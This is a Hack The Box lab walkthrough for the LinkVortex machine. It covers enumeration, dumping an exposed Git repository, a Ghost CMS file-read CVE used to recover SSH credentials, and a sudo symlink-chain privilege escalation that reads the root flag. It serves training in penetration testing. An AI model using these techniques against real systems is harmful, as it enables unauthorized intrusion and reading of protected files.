
# Hack The Box – LinkVortex | Linux Easy
![](images/1.png)
## Introduction

LinkVortex is an easy-rated Linux machine on Hack The Box. The initial enumeration reveals an SSH service and a web server running Ghost CMS.

By examining the web application and its exposed Git repository, we discover information that helps identify a vulnerable Ghost CMS version. Exploiting the vulnerability allows us to retrieve sensitive configuration information and recover SSH credentials for the user `bob`.

After obtaining user access, we investigate the available sudo permissions and discover a privileged Bash script responsible for cleaning symbolic links. By abusing its content-checking functionality and creating a chain of symbolic links, we can read the root flag.

## Machine Information

| Property | Details |
|---|---|
| Machine | LinkVortex |
| Platform | Hack The Box |
| Target IP | 10.10.11.90 |
| Attacker IP | 10.10.14.30 |
| Operating System | Linux |
| Difficulty | Easy |

## 1. Enumeration

### Full Port Scan

I started by performing a full TCP port scan to identify all accessible services on the target.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ nmap -p- -T4 -vvv -oA nmap/full_scan 10.10.11.90
```

The scan identified two open ports:

| Port | Service |
|---|---|
| 22/tcp | SSH |
| 80/tcp | HTTP |

Since only two services were discovered, I performed another scan to gather additional information about them.

### Service Enumeration

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ nmap -sC -sV -p22,80 -oA nmap/service_scan 10.10.11.90
```

The results revealed:

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu
80/tcp open  http    Apache httpd
```

An interesting detail appeared in the HTTP service information:

```text
http-generator: Ghost 5.58
http-title: BitByBit Hardware
```

The website is powered by Ghost CMS version 5.58.

This gives us an idea of what technologies to investigate during web enumeration.

## 2. Web Enumeration

### Inspecting the HTTP Response

Before browsing the website, I used curl to inspect the HTTP response headers.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ curl -v http://10.10.11.90
```

The response indicated that the website redirects visitors to:

```text
linkvortex.htb
```

To access the website using the correct hostname, we need to configure our local hosts file.

### Updating /etc/hosts

Open the hosts file:

```bash
iamwhoiam@stp369:~$ sudo nano /etc/hosts
```

Add the following entry:

```text
10.10.11.90    linkvortex.htb
```

Save the file.

Now we can access the website using:

```text
http://linkvortex.htb
```

The website displays a hardware-related blog named BitByBit Hardware.

### Directory Enumeration

I continued by checking for hidden directories and files that might expose additional application functionality.

Using Gobuster:

```bash
iamwhoiam@stp369:~$ gobuster dir -u http://linkvortex.htb -w /usr/share/wordlists/dirb/common.txt
```

Alternatively, we can use Dirsearch:

```bash
iamwhoiam@stp369:~$ dirsearch -u http://linkvortex.htb
```

I also checked for possible subdomains using a SecLists wordlist:

```bash
iamwhoiam@stp369:~$ gobuster dns -d linkvortex.htb -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
```

### Investigating the Git Repository

During further enumeration, I discovered an exposed Git repository.

An exposed repository can reveal application source code, configuration files, and potentially sensitive information that developers accidentally committed.

I used `git-dumper` to retrieve the repository contents.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ git-dumper http://linkvortex.htb/.git/ ./linkvortex_source
```

After the download completed, I inspected the recovered files.

```bash
iamwhoiam@stp369:~$ cd linkvortex_source
iamwhoiam@stp369:~/linkvortex_source$ ls -la
```

To search for potentially sensitive information, I used grep:

```bash
iamwhoiam@stp369:~/linkvortex_source$ grep -RniE 'password|username|secret|credential' .
```

This helps identify interesting configuration values and application-related information.

## 3. Identifying the Ghost CMS Vulnerability

From the earlier Nmap scan, we already know that the website uses Ghost CMS version 5.58.

I researched this version and discovered a relevant vulnerability:

**CVE-2023-40028 – Ghost CMS Arbitrary File Read**

The vulnerability is associated with improper handling of symbolic links during file uploads.

I found a public GitHub repository containing a proof of concept:

https://github.com/0xyassine/CVE-2023-40028

Reviewing the repository and its Docker configuration provided useful information about the application's internal configuration location.

One important file is:

```text
/var/lib/ghost/config.production.json
```

The configuration file contains database and application-related credentials.

By exploiting the vulnerable file-handling functionality, we can retrieve sensitive configuration information.

The recovered credentials are:

```text
Username: bob@linkvortex.htb
Password: fibber-talented-worth
```

These credentials provide a way to authenticate to the Linux system.

## 4. Initial Access – SSH

Since SSH is available on port 22, I attempted to log in using the recovered credentials.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ ssh bob@linkvortex.htb
```

Enter the recovered password:

```text
fibber-talented-worth
```

After successful authentication, we obtain a shell as `bob`.

**Target Machine:**

```bash
bob@linkvortex:~$ whoami
bob

bob@linkvortex:~$ id
```

We now have initial access to the target.

### Retrieving the User Flag

The user flag is located in Bob's home directory.

```bash
bob@linkvortex:~$ cat user.txt
```

The command displays the user flag.

## 5. Privilege Escalation

### Checking Sudo Permissions

With user access established, I checked which commands Bob is allowed to execute with elevated privileges.

**Target Machine:**

```bash
bob@linkvortex:~$ sudo -l
```

The output reveals an interesting permission:

```text
Matching Defaults entries for bob on linkvortex:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin,
    use_pty,
    env_keep+=CHECK_CONTENT

User bob may run the following commands on linkvortex:
    (ALL) NOPASSWD: /usr/bin/bash /opt/ghost/clean_symlink.sh *.png
```

The important part is:

```text
(ALL) NOPASSWD: /usr/bin/bash /opt/ghost/clean_symlink.sh *.png
```

This means Bob can execute the `clean_symlink.sh` script as root without entering a sudo password.

Another interesting detail is:

```text
env_keep+=CHECK_CONTENT
```

This indicates that the `CHECK_CONTENT` environment variable is preserved when sudo executes the command.

We should investigate how the script uses this variable.

### Analyzing clean_symlink.sh

I opened the script to understand its functionality.

```bash
bob@linkvortex:~$ cat /opt/ghost/clean_symlink.sh
```

The script contains the following logic:

```bash
#!/bin/bash

QUAR_DIR="/var/quarantined"

if [ -z $CHECK_CONTENT ];then
  CHECK_CONTENT=false
fi

LINK=$1

if ! [[ "$LINK" =~ \.png$ ]]; then
  /usr/bin/echo "! First argument must be a png file !"
  exit 2
fi

if /usr/bin/sudo /usr/bin/test -L $LINK;then
  LINK_NAME=$(/usr/bin/basename $LINK)
  LINK_TARGET=$(/usr/bin/readlink $LINK)

  if /usr/bin/echo "$LINK_TARGET" | /usr/bin/grep -Eq '(etc|root)';then
    /usr/bin/echo "! Trying to read critical files, removing link [ $LINK ] !"
    /usr/bin/unlink $LINK
  else
    /usr/bin/echo "Link found [ $LINK ] , moving it to quarantine"
    /usr/bin/mv $LINK $QUAR_DIR/

    if $CHECK_CONTENT;then
      /usr/bin/echo "Content:"
      /usr/bin/cat $QUAR_DIR/$LINK_NAME 2>/dev/null
    fi
  fi
fi
```

### Understanding the Vulnerability

The script performs several operations:

1. It accepts a filename ending in `.png`.
2. It checks whether the supplied file is a symbolic link.
3. It reads the symbolic link's destination.
4. If the destination contains `etc` or `root`, it removes the link.
5. Otherwise, it moves the link into `/var/quarantined`.
6. If `CHECK_CONTENT` is enabled, it displays the contents of the quarantined file.

The interesting part is that the script checks only the immediate destination of the supplied symbolic link.

This creates an opportunity to use multiple symbolic links.

We can create one link that points to another file, which then points to the root flag. The script sees only the first link's destination, allowing the second link to resolve when the script reads the quarantined file.

## 6. Exploiting the Symlink Handling

### Creating the First Symbolic Link

First, create a symbolic link named `flag.txt` that points to the root flag.

**Target Machine:**

```bash
bob@linkvortex:~$ ln -s /root/root.txt flag.txt
```

This creates a link to the restricted root flag.

### Creating the PNG Symbolic Link

Now create another symbolic link named `flag.png`, pointing to the first link.

```bash
bob@linkvortex:~$ ln -s /home/bob/flag.txt flag.png
```

The resulting structure is:

```text
flag.png
   |
   v
/home/bob/flag.txt
   |
   v
/root/root.txt
```
![](images/2.png)

The script checks the destination of `flag.png`, which is `/home/bob/flag.txt`.

Since this immediate destination does not contain `root` or `etc`, the script does not remove it.

### Executing the Script with CHECK_CONTENT Enabled

Now we can enable the `CHECK_CONTENT` variable while executing the script through sudo.

```bash
bob@linkvortex:~$ sudo CHECK_CONTENT=True /usr/bin/bash /opt/ghost/clean_symlink.sh flag.png
```

The script moves `flag.png` into the quarantine directory and then attempts to read its contents.

Because the symbolic link points to `/home/bob/flag.txt`, which itself points to `/root/root.txt`, the final file is resolved and its contents are displayed.

The root flag is therefore exposed through the privileged script.

<badge color="success">Root access achieved</badge>

## 7. Conclusion

LinkVortex demonstrates how exposed source code, vulnerable web applications, and insecure privileged scripts can be combined to compromise a Linux system.

The initial enumeration revealed a Ghost CMS installation running on the web server. By investigating the exposed Git repository and identifying the vulnerable Ghost version, we were able to retrieve sensitive configuration information and recover Bob's SSH credentials.

For privilege escalation, we discovered that Bob could execute a root-owned Bash script without a password. The script's symbolic-link handling and environment-variable functionality allowed us to create a chain of links and read the root flag.

### Key Learning Points

1. **Nmap Enumeration:** Full TCP scans and service detection help identify potential entry points.
2. **Web Enumeration:** Inspecting HTTP responses, hidden directories, and exposed Git repositories can reveal sensitive application information.
3. **Ghost CMS Security:** Vulnerable file-handling mechanisms can expose files outside the intended application directory.
4. **Credential Exposure:** Configuration files and source repositories should never contain publicly accessible secrets.
5. **Sudo Misconfiguration:** Scripts executed with root privileges must validate all user-controlled input.
6. **Symbolic Link Abuse:** Improper symlink validation can allow privileged processes to access restricted files.

**Final Result: LINKVORTEX – PWNED!**

*Disclaimer: This walkthrough is intended for educational purposes and authorized Hack The Box environments only.*
